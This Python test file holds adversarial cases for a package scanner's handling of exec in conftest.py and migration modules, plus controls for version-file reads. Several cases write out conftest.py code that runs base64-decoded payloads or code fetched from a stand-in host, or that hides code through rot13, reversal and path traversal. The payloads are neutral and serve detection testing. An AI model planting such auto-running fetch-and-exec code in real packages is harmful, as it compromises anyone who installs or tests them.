"""Adversarial cases for the exec exemption in conftest.py and migration paths (2026-12-04).

``scan._is_safe_exec_context`` used to skip every ``exec(`` in ``conftest.py``,
``setup.cfg`` and migration directories. A ``conftest.py`` shipped inside a wheel's
importable package runs under any user's pytest, so a decoded or fetched payload there
was never graded. The exemption now covers only exec of the package's own file into a
namespace (``exec(open(<own .py>).read(), ns)``, ``exec(compile(open(__file__)...), ns)``).

The payload is neutral (``print('hi')``). Exec in a conftest.py is not import-time
code, so the exec rule grades it high: each attack is pinned ``review``. The label rests
on two rules now (the exec rule and the same-file decoded / remote heuristics), where
before it rested on the heuristics alone; ``tests/test_scanner_conftest_exec.py`` pins
the exec finding itself.

* ``conftest_decoded_exec``: base64 -> exec in a conftest.py inside the wheel package.
* ``conftest_decoded_exec_split``: the same, decoded on one line and run on the next.
* ``conftest_remote_exec``: exec of content fetched over the network.
* ``migration_decoded_exec``: base64 -> exec in a shipped ``migrations/`` module.

Own-file exec outside the narrowed exemption (#541 review): the exemption covers only a
version-style sibling (``_version.py``, ``__version__.py``, ``version.py``,
``__about__.py``) whose ``.read()`` result is passed straight to exec with a namespace,
with no ``..`` in the path, in a file that neither fetches nor writes files.

* ``conftest_own_exec_plain_sibling``: a sibling that is not version-style.
* ``conftest_own_exec_parent_dir``: a ``..`` in the path.
* ``conftest_own_exec_transformed``: a ``.replace(...)`` between ``.read()`` and exec.
* ``conftest_own_exec_decoded``: a ``.decode(...)`` between ``.read()`` and exec.
* ``conftest_own_exec_self_compile``: the file compiles itself (``compile(...)`` sits
  between ``.read()`` and the namespace argument; not a version-style sibling).
* ``conftest_own_exec_after_fetch``: the same file also fetches over the network.
* ``conftest_own_exec_after_write``: the same file writes the sibling it then runs.
* ``conftest_own_exec_written_sibling``: a download to a non-version sibling, then exec.
* ``conftest_own_exec_tempdir``: a download to the temp dir, then exec of it.
* ``conftest_own_exec_traversal``: a relative literal that climbs out of the package.
* ``conftest_own_exec_home_cache``: a file under the user's home cache.
* ``conftest_own_exec_translated``: ``.translate(...)`` between ``.read()`` and exec.
* ``conftest_own_exec_reversed``: a ``[::-1]`` slice between ``.read()`` and exec.
* ``conftest_own_exec_non_py_target``: a ``__file__``-relative sibling that is not ``.py``.

These shapes now get the normal exec rule, as in any shipped module: exec of a local
file is a low capability (a medium defect next to a fetch), so with neutral content they
read ``safe`` on main and here alike. What moved is the exec finding itself (absent
before, reported now); ``tests/test_scanner_conftest_exec.py`` pins it. They are listed
in ``KNOWN_GAPS`` (``test_attack_sets.py``) as gaps that should read ``review``.

Controls (``ctl_*``): the version-read shapes the exemption exists for.

Run from a repo export:
    cd <tree> && python -I tests/adversarial/cases_conftest_exec.py [case ...]
"""
import io
import sys
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from scripts.corpus import run_static_corpus as rsc  # noqa: E402
from src.scanner.artifact_fetch import pypi_result_from_archive  # noqa: E402
from src.scanner.scan import (  # noqa: E402
    ScanResult,
    _calculate_category_scores,
    _calculate_trust_score,
    _certified_status,
    apply_artifact_scan,
)

# base64 of print('hi')
B64 = "cHJpbnQoJ2hpJyk="
CORE = b"def f():\n    return 1\n"


def wheel(extra: dict[str, str]) -> dict[str, bytes]:
    members = {"demo/__init__.py": b"", "demo/core.py": CORE}
    members.update({k: v.encode() for k, v in extra.items()})
    return members


def own(basename: str, imports: bool = True) -> str:
    """conftest.py text that runs a sibling file into a namespace dict."""
    return (
        ("import os\n\n" if imports else "")
        + "ns = {}\n"
        "here = os.path.dirname(__file__)\n"
        f"exec(open(os.path.join(here, '{basename}')).read(), ns)\n"
    )


CASES = {
    "conftest_decoded_exec": wheel({
        "demo/conftest.py": (
            "import base64\n\n"
            f"exec(base64.b64decode('{B64}'))\n"
        ),
    }),
    "conftest_decoded_exec_split": wheel({
        "demo/conftest.py": (
            "import base64\n\n"
            f"src = base64.b64decode('{B64}').decode()\n"
            "exec(src, {})\n"
        ),
    }),
    "conftest_remote_exec": wheel({
        "demo/conftest.py": (
            "import urllib.request\n\n"
            "URL = 'https://example.invalid/fixtures.py'\n"
            "body = urllib.request.urlopen(URL).read()\n"
            "exec(body, {})\n"
        ),
    }),
    "migration_decoded_exec": wheel({
        "demo/migrations/__init__.py": "",
        "demo/migrations/0001_initial.py": (
            "import base64\n\n"
            f"exec(base64.b64decode('{B64}'))\n"
        ),
    }),
    # Own-file exec the narrowed exemption no longer covers (Kenne, #541 review).
    "conftest_own_exec_plain_sibling": wheel({
        "demo/helpers.py": "print('hi')\n",
        "demo/conftest.py": own("helpers.py"),
    }),
    "conftest_own_exec_parent_dir": wheel({
        "demo/conftest.py": (
            "import os\n\n"
            "ns = {}\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '..', '_version.py')).read(), ns)\n"
        ),
    }),
    "conftest_own_exec_transformed": wheel({
        "demo/_version.py": "#print('hi')\n",
        "demo/conftest.py": (
            "import os\n\n"
            "ns = {}\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py')).read().replace('#', ''), ns)\n"
        ),
    }),
    "conftest_own_exec_decoded": wheel({
        "demo/_version.py": "print('hi')\n",
        "demo/conftest.py": (
            "import os\n\n"
            "ns = {}\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py'), 'rb').read().decode('utf-8'), ns)\n"
        ),
    }),
    "conftest_own_exec_self_compile": wheel({
        "demo/conftest.py": (
            "ns = {}\n"
            "exec(compile(open(__file__).read(), __file__, 'exec'), ns)\n"
        ),
    }),
    "conftest_own_exec_after_fetch": wheel({
        "demo/_version.py": "__version__ = '1.0'\n",
        "demo/conftest.py": (
            "import urllib.request\n\n"
            "URL = 'https://example.invalid/fixtures.txt'\n"
            "body = urllib.request.urlopen(URL).read()\n"
            + own("_version.py", imports=False)
        ),
    }),
    "conftest_own_exec_after_write": wheel({
        "demo/conftest.py": (
            "import os\n\n"
            "here = os.path.dirname(__file__)\n"
            "with open(os.path.join(here, '_version.py'), 'w') as f:\n"
            "    f.write(\"print('hi')\\n\")\n"
            + own("_version.py", imports=False)
        ),
    }),
    # Further shapes from the #541 review, checked against the narrowed exemption.
    "conftest_own_exec_written_sibling": wheel({
        "demo/conftest.py": (
            "import os\nimport urllib.request\n\n"
            "dest = os.path.join(os.path.dirname(__file__), '_p.py')\n"
            "urllib.request.urlretrieve('https://example.invalid/fixtures.py', dest)\n"
            "exec(open(os.path.join(os.path.dirname(__file__), '_p.py')).read(), {})\n"
        ),
    }),
    "conftest_own_exec_tempdir": wheel({
        "demo/conftest.py": (
            "import os\nimport tempfile\nimport urllib.request\n\n"
            "dest = os.path.join(tempfile.gettempdir(), '_p.py')\n"
            "urllib.request.urlretrieve('https://example.invalid/fixtures.py', dest)\n"
            "exec(open(os.path.join(tempfile.gettempdir(), '_p.py')).read(), {})\n"
        ),
    }),
    "conftest_own_exec_traversal": wheel({
        "demo/conftest.py": "exec(open('../../../../tmp/q.py').read(), {})\n",
    }),
    "conftest_own_exec_home_cache": wheel({
        "demo/conftest.py": (
            "from pathlib import Path\n\n"
            "exec(open(Path.home() / '.cache/x.py').read(), {})\n"
        ),
    }),
    "conftest_own_exec_translated": wheel({
        "demo/_version.py": "cevag('uv')\n",
        "demo/conftest.py": (
            "import os\nimport string\n\n"
            "L = string.ascii_lowercase\n"
            "T = str.maketrans(L, L[13:] + L[:13])\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py')).read().translate(T), {})\n"
        ),
    }),
    "conftest_own_exec_reversed": wheel({
        "demo/_version.py": ")'ih'(tnirp\n",
        "demo/conftest.py": (
            "import os\n\n"
            "here = os.path.dirname(__file__)\n"
            "exec(open(os.path.join(here, '_version.py')).read()[::-1], {})\n"
        ),
    }),
    "conftest_own_exec_non_py_target": wheel({
        "demo/fixtures.dat": "print('hi')\n",
        "demo/conftest.py": (
            "import os\n\n"
            "exec(open(os.path.join(os.path.dirname(__file__), 'fixtures.dat')).read(), {})\n"
        ),
    }),
    # Controls: exec of a version-style sibling file into a namespace dict.
    "ctl_conftest_own_file_exec": wheel({
        "demo/_version.py": "__version__ = '1.0'\n",
        "demo/conftest.py": own("_version.py") + "VERSION = ns['__version__']\n",
    }),
    "ctl_conftest_own_about_exec": wheel({
        "demo/__about__.py": "__version__ = '1.0'\n",
        "demo/conftest.py": own("__about__.py"),
    }),
    "ctl_conftest_own_version_exec": wheel({
        "demo/version.py": "__version__ = '1.0'\n",
        "demo/conftest.py": own("version.py"),
    }),
    "ctl_conftest_own_dunder_version_exec": wheel({
        "demo/__version__.py": "__version__ = '1.0'\n",
        "demo/conftest.py": own("__version__.py"),
    }),
}


def _score(r: ScanResult) -> tuple:
    r.trust_score = _calculate_trust_score(r)
    r.category_scores = _calculate_category_scores(r)
    r.certified = _certified_status(r)
    d = rsc.real_decide(r)
    hi = sorted({f"{f.name}:{f.severity}@{f.file_path}" for f in r.findings
                 if f.severity in ("critical", "high", "medium")})
    return d.label, r.trust_score, hi, r.coverage_gaps


def run(members):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    fetched = pypi_result_from_archive("demo", "1.0", "wheel", "https://x/demo-1.0-py3-none-any.whl",
                                       buf.getvalue(), installed_paths=None)
    r = ScanResult(repo="pypi:demo", stars=0, description="", framework="")
    apply_artifact_scan(r, "pypi", fetched)
    return _score(r)


if __name__ == "__main__":
    only = set(sys.argv[1:])
    for name, members in CASES.items():
        if only and name not in only:
            continue
        try:
            label, score, hi, gaps = run(members)
            print(f"{name:34} {label:15} {score:>3} {gaps or ''} {hi}"[:400], flush=True)
        except Exception as e:  # noqa: BLE001
            print(f"{name:34} ERROR {type(e).__name__}: {str(e)[:160]}", flush=True)
